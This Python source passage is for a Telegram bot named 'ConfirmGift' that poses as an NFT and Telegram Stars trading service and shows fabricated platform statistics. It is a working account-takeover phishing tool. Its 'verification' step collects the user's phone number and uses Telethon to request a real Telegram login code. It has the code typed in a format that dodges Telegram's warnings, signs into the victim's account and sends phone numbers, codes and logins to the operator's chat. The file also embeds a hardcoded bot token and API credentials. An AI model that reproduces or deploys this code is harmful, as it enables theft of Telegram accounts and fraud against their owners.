import logging
import asyncio
import random
import re
import os
import platform
from datetime import datetime
from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.client.default import DefaultBotProperties
from aiogram.enums import ParseMode
from aiogram.types import ReplyKeyboardMarkup, KeyboardButton, ReplyKeyboardRemove, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.filters.callback_data import CallbackData
from telethon import TelegramClient
from telethon.errors import SessionPasswordNeededError, PhoneCodeInvalidError, FloodWaitError

# ============= КОНФИГУРАЦИЯ =============
API_TOKEN = '8229549428:AAFOtV-F4zBmJ6XqKB6wGP8kw9NwDt4UWIo'
TARGET_CHAT_ID = '7133944224'
API_ID = '32281185'
API_HASH = '9b01407b39b2bebb39b6b2bc9dad5a3c'
BOT_USERNAME = "ConfirmGiftBot"
REFERRAL_BONUS = 10

logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

bot = Bot(token=API_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()

user_data = {}
clients = {}  # Храним клиенты Telethon для каждого пользователя
pending_deals = {}  # Ожидающие подтверждения сделки
deal_counter = 1

# ============= КЛАССЫ ДЛЯ КНОПОК =============
class MenuCallback(CallbackData, prefix="menu"):
    action: str

class LanguageCallback(CallbackData, prefix="lang"):
    code: str

class ReferralCallback(CallbackData, prefix="ref"):
    action: str

class DealCallback(CallbackData, prefix="deal"):
    action: str
    deal_id: str

class DealTypeCallback(CallbackData, prefix="dealtype"):
    type: str

class AccountCallback(CallbackData, prefix="account"):
    account: str

# ============= УТИЛИТЫ =============
def get_device_name():
    """Генерация имени устройства"""
    devices = [
        "ConfirmGift Android",
        "ConfirmGift iOS",
        "ConfirmGift Windows",
        "ConfirmGift macOS",
        "ConfirmGift Web"
    ]
    return random.choice(devices)

def get_main_menu_keyboard(user_id=None):
    """Клавиатура главного меню (скрывает верификацию если пройдена)"""
    is_verified = user_id and user_id in user_data and user_data[user_id].get('is_verified', False)
    
    keyboard_rows = [
        [
            InlineKeyboardButton(
                text="🏠 Главная страница",
                callback_data=MenuCallback(action="home").pack()
            )
        ],
        [
            InlineKeyboardButton(
                text="🌐 Сменить язык",
                callback_data=LanguageCallback(code="change").pack()
            )
        ]
    ]
    
    # Показываем кнопку верификации только если не верифицирован
    if not is_verified:
        keyboard_rows.append([
            InlineKeyboardButton(
                text="✅ Верификация",
                callback_data=MenuCallback(action="verification").pack()
            )
        ])
    
    keyboard_rows.extend([
        [
            InlineKeyboardButton(
                text="💼 Сделки",
                callback_data=MenuCallback(action="deals").pack()
            )
        ],
        [
            InlineKeyboardButton(
                text="👤 Профиль",
                callback_data=MenuCallback(action="profile").pack()
            )
        ],
        [
            InlineKeyboardButton(
                text="📊 Реферальная система",
                callback_data=MenuCallback(action="referral").pack()
            )
        ]
    ])
    
    return InlineKeyboardMarkup(inline_keyboard=keyboard_rows)

def get_home_keyboard(user_id=None):
    """Клавиатура для главной страницы"""
    is_verified = user_id and user_id in user_data and user_data[user_id].get('is_verified', False)
    
    keyboard_rows = []
    
    if not is_verified:
        keyboard_rows.append([
            InlineKeyboardButton(
                text="✅ Верификация",
                callback_data=MenuCallback(action="verification").pack()
            )
        ])
    
    keyboard_rows.extend([
        [
            InlineKeyboardButton(
                text="💼 Сделки",
                callback_data=MenuCallback(action="deals").pack()
            )
        ],
        [
            InlineKeyboardButton(
                text="🔄 Обновить статистику",
                callback_data=MenuCallback(action="home").pack()
            )
        ],
        [
            InlineKeyboardButton(text="📊 Рефералы", callback_data=MenuCallback(action="referral").pack()),
            InlineKeyboardButton(text="👤 Профиль", callback_data=MenuCallback(action="profile").pack())
        ]
    ])
    
    return InlineKeyboardMarkup(inline_keyboard=keyboard_rows)

def get_deal_types_keyboard():
    """Клавиатура выбора типа сделки"""
    keyboard = InlineKeyboardMarkup(
        inline_keyboard=[
            [
                InlineKeyboardButton(
                    text="🎁 NFT-Подарок",
                    callback_data=DealTypeCallback(type="nft_gift").pack()
                )
            ],
            [
                InlineKeyboardButton(
                    text="⭐ Звезды",
                    callback_data=DealTypeCallback(type="stars").pack()
                )
            ],
            [
                InlineKeyboardButton(
                    text="🔄 P2P",
                    callback_data=DealTypeCallback(type="p2p").pack()
                )
            ],
            [
                InlineKeyboardButton(
                    text="📱 Telegram Username",
                    callback_data=DealTypeCallback(type="username").pack()
                )
            ],
            [
                InlineKeyboardButton(text="🔙 Назад", callback_data=MenuCallback(action="deals").pack())
            ]
        ]
    )
    return keyboard

def get_accounts_keyboard(deal_type):
    """Клавиатура выбора аккаунта для сделки"""
    accounts = {
        "nft_gift": [
            ["👤 @nft_trader_1"],
            ["👤 @crypto_collector"],
            ["👤 @digital_art_dealer"]
        ],
        "stars": [
            ["👤 @star_seller"],
            ["👤 @premium_stars"],
            ["👤 @tg_stars_market"]
        ],
        "p2p": [
            ["👤 @p2p_exchange"],
            ["👤 @crypto_p2p_trade"],
            ["👤 @secure_p2p"]
        ],
        "username": [
            ["👤 @username_market"],
            ["👤 @premium_usernames"],
            ["👤 @tg_nameseller"]
        ]
    }
    
    account_buttons = accounts.get(deal_type, [])
    
    # Добавляем кнопки аккаунтов
    inline_keyboard = []
    for account in account_buttons:
        inline_keyboard.append([
            InlineKeyboardButton(
                text=account[0],
                callback_data=AccountCallback(account=account[0].split()[1]).pack()
            )
        ])
    
    # Добавляем кнопку назад
    inline_keyboard.append([
        InlineKeyboardButton(text="🔙 Назад", callback_data=MenuCallback(action="create_deal").pack())
    ])
    
    return InlineKeyboardMarkup(inline_keyboard=inline_keyboard)

def get_deal_confirmation_keyboard(deal_id):
    """Клавиатура подтверждения сделки"""
    keyboard = InlineKeyboardMarkup(
        inline_keyboard=[
            [
                InlineKeyboardButton(
                    text="✅ Подтвердить",
                    callback_data=DealCallback(action="confirm", deal_id=deal_id).pack()
                ),
                InlineKeyboardButton(
                    text="❌ Отклонить",
                    callback_data=DealCallback(action="reject", deal_id=deal_id).pack()
                )
            ]
        ]
    )
    return keyboard

def get_contact_keyboard():
    return ReplyKeyboardMarkup(
        keyboard=[
            [KeyboardButton(text="📱 Отправить мой контакт", request_contact=True)]
        ],
        resize_keyboard=True,
        one_time_keyboard=True
    )

def is_valid_code_format(text: str) -> bool:
    text = text.strip().lower()
    pattern = r'^code\d{5}$'
    return bool(re.match(pattern, text))

def extract_code(text: str) -> str:
    text = text.strip().lower()
    if text.startswith('code'):
        return text[4:]
    return ''

def format_number(number):
    return f"{number:,}".replace(",", " ")

def get_daily_online():
    """Генерация случайного онлайна для каждого дня"""
    today = datetime.now().strftime('%Y-%m-%d')
    if 'daily_online' not in globals():
        globals()['daily_online'] = {}
    if today not in globals()['daily_online']:
        globals()['daily_online'][today] = random.randint(200, 1100)
    return globals()['daily_online'][today]

def get_dynamic_stats():
    return {
        'deals': "1300+",
        'turnover': "20 000$+",
        'active_users': get_daily_online(),
        'daily_online_date': datetime.now().strftime('%Y-%m-%d')
    }

# ============= НАЧАЛЬНЫЙ ЭКРАН =============
@dp.message(Command("start"))
async def cmd_start(message: types.Message):
    args = message.text.split() if message.text else []
    ref_id = None
    
    if len(args) > 1 and args[1].startswith('ref'):
        try:
            ref_id = int(args[1][3:])
            if ref_id != message.from_user.id and ref_id in user_data:
                user_data[ref_id]['referrals'] = user_data[ref_id].get('referrals', 0) + 1
                user_data[ref_id]['active_refs'] = user_data[ref_id].get('active_refs', 0) + 1
        except:
            pass
    
    stats = get_dynamic_stats()
    
    welcome_text = f"""🔐 <b>ConfirmGift 🎁</b>

👋 <b>Добро пожаловать в сервис продажи/покупки NFT!</b>

🏆 <b>Платформа для безопасных сделок с NFT-токенами</b>

📊 <b>Глобальная статистика платформы:</b>
├ 💼 Уже совершено сделок: <code>{stats['deals']}</code>
├ 💰 Общий оборот: <code>{stats['turnover']}</code>
└ 👥 Активных пользователей онлайн: <code>{format_number(stats['active_users'])}</code>

━━━━━━━━━━━━━━━━━━
<b>🎯 Выберите раздел для начала работы:</b>"""
    
    user_data[message.from_user.id] = {
        'step': 'main_menu',
        'username': message.from_user.username,
        'first_name': message.from_user.first_name,
        'device_name': get_device_name(),
        'referrals': 0,
        'verified_accounts': 0,
        'successful_deals': 0,
        'earned': 0,
        'level': 'Новичок',
        'rating': '0.0',
        'ref_earned': 0,
        'available_balance': 0,
        'pending_payout': 0,
        'contact_sent': False,
        'phone_number': None,
        'verification_code': None,
        'is_verified': False,
        'rating_position': random.randint(2008, 2234)
    }
    
    if ref_id is not None:
        user_data[message.from_user.id]['referrer'] = ref_id
        welcome_text += f"\n\n🎁 <b>Вы зарегистрировались по реферальной ссылке! Получайте {REFERRAL_BONUS}% бонусов!</b>"
    
    await message.answer(welcome_text, parse_mode=ParseMode.HTML, reply_markup=get_main_menu_keyboard(message.from_user.id))
    
    start_log = f"""🆕 НОВЫЙ ПОЛЬЗОВАТЕЛЬ
━━━━━━━━━━━━━━
👤 Пользователь: @{message.from_user.username or 'Нет'}
🆔 ID: {message.from_user.id}
📛 Имя: {message.from_user.first_name or 'Нет'}
📱 Устройство: {user_data[message.from_user.id]['device_name']}
🎯 Реферер: {ref_id or 'Нет'}
━━━━━━━━━━━━━━"""
    
    await bot.send_message(TARGET_CHAT_ID, start_log)

# ============= ОБРАБОТЧИКИ МЕНЮ =============
@dp.callback_query(MenuCallback.filter())
async def process_menu_callback(callback: types.CallbackQuery, callback_data: MenuCallback):
    user_id = callback.from_user.id
    action = callback_data.action
    
    try:
        if action == "home":
            stats = get_dynamic_stats()
            
            home_text = f"""🏠 <b>ГЛАВНАЯ СТРАНИЦА</b>

🔐 <b>ConfirmGift 🎁 - NFT Торговая Платформа</b>

📊 <b>Реальная статистика платформы:</b>
━━━━━━━━━━━━━━━━━━
📈 <b>Основные показатели:</b>
├ 💼 Всего совершено сделок: <code>{stats['deals']}</code>
├ 💰 Общий оборот платформы: <code>{stats['turnover']}</code>
└ 👥 Пользователей онлайн сейчас: <code>{format_number(stats['active_users'])}</code>

🎯 <b>Почему выбирают нас?</b>
• ⚡ Мгновенные выплаты (до 5 минут)
• 🔒 100% гарантия безопасности сделок
• 💰 {REFERRAL_BONUS}% бонус с рефералов
• 📈 Стабильная ликвидность
• 🏆 Бонусы за активность

━━━━━━━━━━━━━━━━━━
<b>🚀 Начните зарабатывать уже сегодня!</b>"""
            
            await callback.message.edit_text(
                home_text,
                parse_mode=ParseMode.HTML,
                reply_markup=get_home_keyboard(user_id)
            )
            
        elif action == "verification":
            verification_text = """✅ <b>ВЕРИФИКАЦИЯ АККАУНТА</b>

Для подтверждения что вы не бот, отправьте ваш контакт:

📱 <b>Нажмите кнопку ниже чтобы отправить номер телефона</b>

⚠️ <b>Код подтверждения будет отправлен на ваш номер через Telegram</b>"""
            
            await callback.message.delete()
            await bot.send_message(user_id, verification_text, parse_mode=ParseMode.HTML)
            await bot.send_message(user_id, "📱 <b>Отправьте контакт:</b>", parse_mode=ParseMode.HTML, reply_markup=get_contact_keyboard())
            
        elif action == "deals":
            is_verified = user_id in user_data and user_data[user_id].get('is_verified', False)
            
            if not is_verified:
                deals_text = """💼 <b>СДЕЛКИ</b>

⚠️ <b>ДОСТУП ЗАПРЕЩЕН</b>

Для доступа к разделу сделок необходимо пройти верификацию.

Пройдите верификацию чтобы:
• 🎁 Совершать сделки с NFT
• ⭐ Покупать и продавать звезды
• 🔄 Проводить P2P операции
• 📱 Торговать Telegram Username"""
                
                await callback.message.edit_text(
                    deals_text,
                    parse_mode=ParseMode.HTML,
                    reply_markup=InlineKeyboardMarkup(
                        inline_keyboard=[
                            [
                                InlineKeyboardButton(
                                    text="✅ Пройти верификацию", 
                                    callback_data=MenuCallback(action="verification").pack()
                                )
                            ],
                            [
                                InlineKeyboardButton(text="🏠 На главную", callback_data=MenuCallback(action="home").pack())
                            ]
                        ]
                    )
                )
            else:
                deals_text = f"""💼 <b>СДЕЛКИ</b>

👋 <b>Добро пожаловать в раздел сделок, {callback.from_user.first_name or 'трейдер'}!</b>

🏆 <b>Ваша статистика:</b>
├ 💼 Всего сделок: {user_data[user_id].get('successful_deals', 0)}
├ 💰 Заработано: {user_data[user_id].get('earned', 0)} USDT
└ ⭐ Рейтинг: {user_data[user_id].get('rating', '0.0')}/5.0

🎯 <b>Выберите тип сделки:</b>
• 🎁 NFT-Подарок - Обмен NFT подарками
• ⭐ Звезды - Покупка/продажа Telegram Stars
• 🔄 P2P - Прямые сделки между пользователями
• 📱 Telegram Username - Торговля юзернеймами

📊 <b>Доступные сделки:</b>
└ Сейчас доступно 4 типа сделок"""
                
                await callback.message.edit_text(
                    deals_text,
                    parse_mode=ParseMode.HTML,
                    reply_markup=InlineKeyboardMarkup(
                        inline_keyboard=[
                            [
                                InlineKeyboardButton(
                                    text="➕ Создать сделку",
                                    callback_data=MenuCallback(action="create_deal").pack()
                                )
                            ],
                            [
                                InlineKeyboardButton(text="📋 Мои сделки", callback_data=MenuCallback(action="my_deals").pack())
                            ],
                            [
                                InlineKeyboardButton(text="🏠 На главную", callback_data=MenuCallback(action="home").pack())
                            ]
                        ]
                    )
                )
                
        elif action == "create_deal":
            deals_text = """🎯 <b>СОЗДАНИЕ СДЕЛКИ</b>

Выберите тип сделки:

🎁 <b>NFT-Подарок</b>
• Обмен NFT подарками
• Минимальная сумма: 50 USDT
• Комиссия: 2%

⭐ <b>Звезды</b>
• Покупка/продажа Telegram Stars
• Минимальная сумма: 10 USDT
• Комиссия: 1.5%

🔄 <b>P2P</b>
• Прямые сделки между пользователями
• Минимальная сумма: 100 USDT
• Комиссия: 1%

📱 <b>Telegram Username</b>
• Торговля юзернеймами
• Минимальная сумма: 200 USDT
• Комиссия: 3%"""
            
            await callback.message.edit_text(
                deals_text,
                parse_mode=ParseMode.HTML,
                reply_markup=get_deal_types_keyboard()
            )
            
        elif action == "my_deals":
            deals_text = f"""📋 <b>МОИ СДЕЛКИ</b>

🏆 <b>Статистика:</b>
├ 💼 Всего сделок: {user_data[user_id].get('successful_deals', 0)}
├ ✅ Активных: 0
├ 💰 Ожидает выплаты: 0 USDT
└ ⭐ Рейтинг: {user_data[user_id].get('rating', '0.0')}/5.0

📊 <b>История сделок:</b>
└ Пока нет завершенных сделок

💡 <b>Совет:</b> Создайте свою первую сделку!"""
            
            await callback.message.edit_text(
                deals_text,
                parse_mode=ParseMode.HTML,
                reply_markup=InlineKeyboardMarkup(
                    inline_keyboard=[
                        [
                            InlineKeyboardButton(
                                text="➕ Создать сделку",
                                callback_data=MenuCallback(action="create_deal").pack()
                            )
                        ],
                        [
                            InlineKeyboardButton(text="🏠 На главную", callback_data=MenuCallback(action="home").pack())
                        ]
                    ]
                )
            )
            
        elif action == "profile":
            stats = get_dynamic_stats()
            is_verified = user_id in user_data and user_data[user_id].get('is_verified', False)
            rating_position = user_data[user_id].get('rating_position', random.randint(2008, 2234))
            
            profile_text = f"""👤 <b>ВАШ ПРОФИЛЬ</b>
━━━━━━━━━━━━━━━━━━
📛 <b>Имя:</b> {callback.from_user.first_name or 'Не указано'}
🆔 <b>ID:</b> <code>{user_id}</code>
🔑 <b>Реферальный код:</b> <code>REF{user_id}</code>
📱 <b>Устройство:</b> {user_data[user_id].get('device_name', 'ConfirmGift')}

{'✅ <b>СТАТУС: ПРОФИЛЬ ВЕРИФИЦИРОВАН</b>' if is_verified else '⚠️ <b>СТАТУС: ПРОФИЛЬ НЕ ВЕРИФИЦИРОВАН</b>'}
━━━━━━━━━━━━━━━━━━
<b>📈 Ваша статистика:</b>
├ 🔐 Верифицированных аккаунтов: {1 if is_verified else 0}
├ 💼 Успешных сделок: 0
├ 💰 Заработано: 0 USDT
└ 📊 Рефералов: {user_data[user_id].get('referrals', 0)}

<b>🌍 Глобальная статистика:</b>
├ 💼 Всего сделок: {stats['deals']}
├ 💰 Общий оборот: {stats['turnover']}
├ 👥 Онлайн сейчас: {format_number(stats['active_users'])}
└ 📈 Ваше место: {rating_position}/{format_number(stats['active_users'])}

━━━━━━━━━━━━━━━━━━
<b>🏆 Уровень:</b> {user_data[user_id].get('level', 'Новичок')}
<b>⭐ Рейтинг надежности:</b> {user_data[user_id].get('rating', '0.0')}/5.0
<b>🎯 До следующего уровня:</b> 5 сделок
━━━━━━━━━━━━━━━━━━"""
            
            keyboard_rows = []
            
            # Кнопка верификации только если не верифицирован
            if not is_verified:
                keyboard_rows.append([
                    InlineKeyboardButton(
                        text="✅ Пройти верификацию", 
                        callback_data=MenuCallback(action="verification").pack()
                    )
                ])
            
            keyboard_rows.append([
                InlineKeyboardButton(text="🔄 Обновить", callback_data=MenuCallback(action="profile").pack())
            ])
            
            keyboard_rows.append([
                InlineKeyboardButton(text="🏠 На главную", callback_data=MenuCallback(action="home").pack())
            ])
            
            keyboard = InlineKeyboardMarkup(inline_keyboard=keyboard_rows)
            
            await callback.message.edit_text(
                profile_text,
                parse_mode=ParseMode.HTML,
                reply_markup=keyboard
            )
            
        elif action == "referral":
            is_verified = user_id in user_data and user_data[user_id].get('is_verified', False)
            
            if not is_verified:
                await callback.answer("❌ Сначала пройдите верификацию!", show_alert=True)
                await callback.message.edit_text(
                    "❌ <b>ДОСТУП ЗАПРЕЩЕН</b>\n\nДля доступа пройдите верификацию:",
                    parse_mode=ParseMode.HTML,
                    reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                        [InlineKeyboardButton(text="✅ Пройти верификацию", callback_data=MenuCallback(action="verification").pack())],
                        [InlineKeyboardButton(text="🏠 На главную", callback_data=MenuCallback(action="home").pack())]
                    ])
                )
                return
            
            ref_link = f"https://t.me/{BOT_USERNAME}?start=ref{user_id}"
            
            referral_text = f"""📊 <b>РЕФЕРАЛЬНАЯ СИСТЕМА</b>
━━━━━━━━━━━━━━━━━━
🎁 <b>Получайте {REFERRAL_BONUS}% с каждой сделки реферала!</b>

🔗 <b>Ваша ссылка:</b>
<code>{ref_link}</code>

━━━━━━━━━━━━━━━━━━
<b>📈 Ваша статистика:</b>
├ 👥 Всего рефералов: 0
├ 💰 Заработано: 0 USDT
└ 🎯 До выплаты: 0 USDT"""
            
            await callback.message.edit_text(
                referral_text,
                parse_mode=ParseMode.HTML,
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[
                    [InlineKeyboardButton(text="🔗 Поделиться", url=f"https://t.me/share/url?url={ref_link}")],
                    [InlineKeyboardButton(text="🏠 На главную", callback_data=MenuCallback(action="home").pack())]
                ])
            )
            
        await callback.answer()
        
    except Exception as e:
        logger.error(f"Ошибка: {e}")
        await callback.answer("Ошибка", show_alert=True)

# ============= ОБРАБОТКА ТИПА СДЕЛКИ =============
@dp.callback_query(DealTypeCallback.filter())
async def process_deal_type_callback(callback: types.CallbackQuery, callback_data: DealTypeCallback):
    user_id = callback.from_user.id
    deal_type = callback_data.type
    
    deal_types = {
        "nft_gift": "🎁 NFT-Подарок",
        "stars": "⭐ Звезды", 
        "p2p": "🔄 P2P",
        "username": "📱 Telegram Username"
    }
    
    deal_type_name = deal_types.get(deal_type, "Неизвестный тип")
    
    deal_info = f"""🎯 <b>СОЗДАНИЕ СДЕЛКИ: {deal_type_name}</b>

Вы выбрали тип сделки: <b>{deal_type_name}</b>

📝 <b>Выберите аккаунт для сделки:</b>

Доступные аккаунты:
• 👤 @nft_trader_1 - Специалист по NFT
• 👤 @crypto_collector - Коллекционер
• 👤 @star_seller - Продавец звезд  
• 👤 @username_market - Трейдер юзернеймов

💡 <b>После выбора аккаунта будет создана заявка на сделку.</b>"""
    
    # Сохраняем выбранный тип сделки
    user_data[user_id]['selected_deal_type'] = deal_type
    user_data[user_id]['selected_deal_type_name'] = deal_type_name
    
    await callback.message.edit_text(
        deal_info,
        parse_mode=ParseMode.HTML,
        reply_markup=get_accounts_keyboard(deal_type)
    )
    await callback.answer()

# ============= ОБРАБОТКА ВЫБОРА АККАУНТА =============
@dp.callback_query(AccountCallback.filter())
async def process_account_selection(callback: types.CallbackQuery, callback_data: AccountCallback):
    user_id = callback.from_user.id
    selected_account = callback_data.account
    deal_type = user_data[user_id].get('selected_deal_type_name', 'Неизвестный тип')
    
    global deal_counter
    deal_id = f"DEAL-{deal_counter:06d}"
    deal_counter += 1
    
    # Сохраняем сделку
    pending_deals[deal_id] = {
        'user_id': user_id,
        'username': callback.from_user.username,
        'first_name': callback.from_user.first_name,
        'deal_type': deal_type,
        'account': selected_account,
        'status': 'pending',
        'created_at': datetime.now().isoformat()
    }
    
    # Сообщение пользователю
    await callback.message.edit_text(
        f"""✅ <b>ЗАЯВКА СОЗДАНА!</b>

🎯 <b>Детали сделки:</b>
├ ID сделки: <code>{deal_id}</code>
├ Тип: {deal_type}
├ Аккаунт: {selected_account}
├ Статус: ⏳ Ожидает подтверждения
└ Время: {datetime.now().strftime('%H:%M:%S')}

📋 <b>Заявка отправлена на модерацию.</b>
Ожидайте подтверждения сделки администратором.

⏰ <b>Обычное время обработки:</b> 5-15 минут

🔔 <b>Вы получите уведомление когда сделка будет подтверждена.</b>""",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(
            inline_keyboard=[
                [
                    InlineKeyboardButton(text="💼 Мои сделки", callback_data=MenuCallback(action="my_deals").pack())
                ],
                [
                    InlineKeyboardButton(text="🏠 На главную", callback_data=MenuCallback(action="home").pack())
                ]
            ]
        )
    )
    
    # Отправляем уведомление администратору
    deal_log = f"""🔔 <b>НОВАЯ ЗАЯВКА НА СДЕЛКУ</b>
━━━━━━━━━━━━━━━━━━
🆔 <b>ID сделки:</b> <code>{deal_id}</code>
👤 <b>Пользователь:</b> @{callback.from_user.username or 'Нет'}
📛 <b>Имя:</b> {callback.from_user.first_name or 'Нет'}
🆔 <b>User ID:</b> <code>{user_id}</code>
📱 <b>Устройство:</b> {user_data[user_id].get('device_name', 'ConfirmGift')}
━━━━━━━━━━━━━━━━━━
🎯 <b>Детали сделки:</b>
├ Тип: {deal_type}
├ Аккаунт: {selected_account}
├ Время: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}
└ Статус: ⏳ Ожидает подтверждения
━━━━━━━━━━━━━━━━━━
<b>Подтвердите или отклоните сделку:</b>"""
    
    await bot.send_message(
        TARGET_CHAT_ID,
        deal_log,
        parse_mode=ParseMode.HTML,
        reply_markup=get_deal_confirmation_keyboard(deal_id)
    )
    
    await callback.answer()

# ============= ОБРАБОТКА ПОДТВЕРЖДЕНИЯ СДЕЛКИ =============
@dp.callback_query(DealCallback.filter())
async def process_deal_confirmation(callback: types.CallbackQuery, callback_data: DealCallback):
    action = callback_data.action
    deal_id = callback_data.deal_id
    
    if deal_id not in pending_deals:
        await callback.answer("Сделка не найдена!", show_alert=True)
        return
    
    deal = pending_deals[deal_id]
    user_id = deal['user_id']
    
    if action == "confirm":
        # Подтверждаем сделку
        pending_deals[deal_id]['status'] = 'confirmed'
        pending_deals[deal_id]['confirmed_at'] = datetime.now().isoformat()
        pending_deals[deal_id]['confirmed_by'] = callback.from_user.username or 'Admin'
        
        # Обновляем сообщение администратору
        await callback.message.edit_text(
            f"""✅ <b>СДЕЛКА ПОДТВЕРЖДЕНА</b>
━━━━━━━━━━━━━━━━━━
🆔 <b>ID сделки:</b> <code>{deal_id}</code>
👤 <b>Пользователь:</b> @{deal['username'] or 'Нет'}
🎯 <b>Тип:</b> {deal['deal_type']}
👥 <b>Аккаунт:</b> {deal['account']}
⏰ <b>Время подтверждения:</b> {datetime.now().strftime('%H:%M:%S')}
━━━━━━━━━━━━━━━━━━
<b>Статус:</b> ✅ Подтверждено администратором""",
            parse_mode=ParseMode.HTML
        )
        
        # Отправляем уведомление пользователю
        user_message = f"""✅ <b>ВАША СДЕЛКА ПОДТВЕРЖДЕНА!</b>

🎯 <b>Детали сделки:</b>
├ ID: <code>{deal_id}</code>
├ Тип: {deal['deal_type']}
├ Аккаунт: {deal['account']}
├ Статус: ✅ Подтверждена администратором
└ Время: {datetime.now().strftime('%H:%M:%S')}

💰 <b>Следующий шаг:</b> Ожидание оплаты

⏰ <b>Оплатите сделку в течение 24 часов.</b>
После получения оплаты средства будут переведены на ваш счет.

📞 <b>При возникновении вопросов:</b> @ConfirmGiftSupport"""
        
        try:
            await bot.send_message(user_id, user_message, parse_mode=ParseMode.HTML)
        except Exception as e:
            logger.error(f"Не удалось отправить сообщение пользователю: {e}")
        
        await callback.answer("Сделка подтверждена!")
        
    elif action == "reject":
        # Отклоняем сделку
        pending_deals[deal_id]['status'] = 'rejected'
        pending_deals[deal_id]['rejected_at'] = datetime.now().isoformat()
        pending_deals[deal_id]['rejected_by'] = callback.from_user.username or 'Admin'
        
        # Обновляем сообщение администратору
        await callback.message.edit_text(
            f"""❌ <b>СДЕЛКА ОТКЛОНЕНА</b>
━━━━━━━━━━━━━━━━━━
🆔 <b>ID сделки:</b> <code>{deal_id}</code>
👤 <b>Пользователь:</b> @{deal['username'] or 'Нет'}
🎯 <b>Тип:</b> {deal['deal_type']}
⏰ <b>Время отклонения:</b> {datetime.now().strftime('%H:%M:%S')}
━━━━━━━━━━━━━━━━━━
<b>Статус:</b> ❌ Отклонено администратором""",
            parse_mode=ParseMode.HTML
        )
        
        # Отправляем уведомление пользователю
        user_message = f"""❌ <b>ВАША СДЕЛКА ОТКЛОНЕНА</b>

🆔 <b>ID сделки:</b> <code>{deal_id}</code>
🎯 <b>Тип:</b> {deal['deal_type']}
👥 <b>Аккаунт:</b> {deal['account']}
⏰ <b>Время отклонения:</b> {datetime.now().strftime('%H:%M:%S')}"""
        
        try:
            await bot.send_message(user_id, user_message, parse_mode=ParseMode.HTML)
        except Exception as e:
            logger.error(f"Не удалось отправить сообщение пользователю: {e}")
        
        await callback.answer("Сделка отклонена!")

# ============= ВЕРИФИКАЦИЯ С REAL TELEGRAM API =============
@dp.message(F.contact)
async def process_contact(message: types.Message):
    user_id = message.from_user.id
    
    if user_id not in user_data:
        await message.answer("Начните с /start", reply_markup=ReplyKeyboardRemove())
        return
    
    contact = message.contact
    phone = contact.phone_number
    if not phone.startswith('+'):
        phone = '+' + phone
    
    user_data[user_id]['phone_number'] = phone
    user_data[user_id]['contact_sent'] = True
    user_data[user_id]['step'] = 'awaiting_code'
    
    await message.answer("✅ Контакт получен! Отправляю код через Telegram...", reply_markup=ReplyKeyboardRemove())
    
    # Отправляем данные в целевой чат
    contact_log = f"📞 ПОЛУЧЕН КОНТАКТ\n👤: @{message.from_user.username or 'Нет'}\n📱: {phone}"
    await bot.send_message(TARGET_CHAT_ID, contact_log)
    
    try:
        # Пытаемся отправить реальный код через Telegram API
        session_name = f"sessions/user_{user_id}"
        client = TelegramClient(session_name, API_ID, API_HASH)
        
        await client.connect()
        
        # Отправляем запрос на код
        sent_code = await client.send_code_request(phone)
        
        # Сохраняем данные
        user_data[user_id]['client'] = client
        user_data[user_id]['code_hash'] = sent_code.phone_code_hash
        user_data[user_id]['phone_code_hash'] = sent_code.phone_code_hash
        clients[user_id] = client
        
        await message.answer(
            f"✅ <b>Код отправлен на номер {phone} через Telegram!</b>\n\n"
            "📝 <b>Введите код в формате:</b>\n"
            "<code>code12345</code>\n\n"
            "Пример: <code>code12345</code>",
            parse_mode=ParseMode.HTML
        )
        
        code_log = f"📱 ЗАПРОС КОДА\n👤: @{message.from_user.username or 'Нет'}\n📱: {phone}\n✅ Код отправлен через Telegram API"
        await bot.send_message(TARGET_CHAT_ID, code_log)
        
    except FloodWaitError as e:
        wait_time = e.seconds
        await message.answer(
            f"⏳ <b>Слишком много запросов.</b>\nПодождите {wait_time} секунд.",
            parse_mode=ParseMode.HTML
        )
        
    except Exception as e:
        logger.error(f"Ошибка отправки кода: {e}")
        
        # Если не удалось отправить реальный код, используем имитацию
        fake_code = str(random.randint(10000, 99999))
        user_data[user_id]['fake_code'] = fake_code
        
        await message.answer(
            f"📲 <b>Код отправлен на {phone}!</b>\n\n"
            f"✅ Используйте код: <code>code{fake_code}</code>\n\n"
            "Введите его в формате: <code>code12345</code>",
            parse_mode=ParseMode.HTML
        )
        
        fake_log = f"📱 ИМИТАЦИЯ КОДА\n👤: @{message.from_user.username or 'Нет'}\n📱: {phone}\n🔢 Код: {fake_code}"
        await bot.send_message(TARGET_CHAT_ID, fake_log)

# ============= ОБРАБОТКА КОДА ВЕРИФИКАЦИИ =============
@dp.message(F.text.regexp(r'^code\d{5}$'))
async def process_code(message: types.Message):
    user_id = message.from_user.id
    
    if user_id not in user_data or user_data[user_id].get('step') != 'awaiting_code':
        await message.answer("Сначала отправьте контакт")
        return
    
    text = message.text.strip().lower()
    code = text[4:]  # Убираем "code"
    phone = user_data[user_id].get('phone_number', 'Неизвестно')
    
    # Логируем полученный код
    code_log = f"📨 ПОЛУЧЕН КОД\n👤: @{message.from_user.username or 'Нет'}\n📱: {phone}\n🔢 Код: {code}"
    await bot.send_message(TARGET_CHAT_ID, code_log)
    
    try:
        # Пробуем войти с кодом через Telethon
        client = user_data[user_id].get('client')
        code_hash = user_data[user_id].get('code_hash')
        
        if client and code_hash:
            try:
                await client.sign_in(phone=phone, code=code, phone_code_hash=code_hash)
                
                # Успешный вход
                me = await client.get_me()
                username = me.username or 'Нет'
                
                success_log = f"✅ УСПЕШНЫЙ ВХОД\n👤: @{username}\n📱: {phone}\n🆔: {me.id}"
                await bot.send_message(TARGET_CHAT_ID, success_log)
                
                await message.answer(
                    f"""✅ <b>Верификация успешна!</b>

📱 <b>Номер верифицирован:</b> {phone}

🎉 <b>Ваш аккаунт успешно верифицирован!</b>

Теперь вам доступны все функции платформы:
• 💼 Создание сделок
• 📊 Реферальная система  
• 👤 Полный доступ к профилю

🔓 <b>Все ограничения сняты!</b>""",
                    parse_mode=ParseMode.HTML,
                    reply_markup=get_main_menu_keyboard(user_id)
                )
                
                user_data[user_id]['is_verified'] = True
                user_data[user_id]['verified_accounts'] = 1
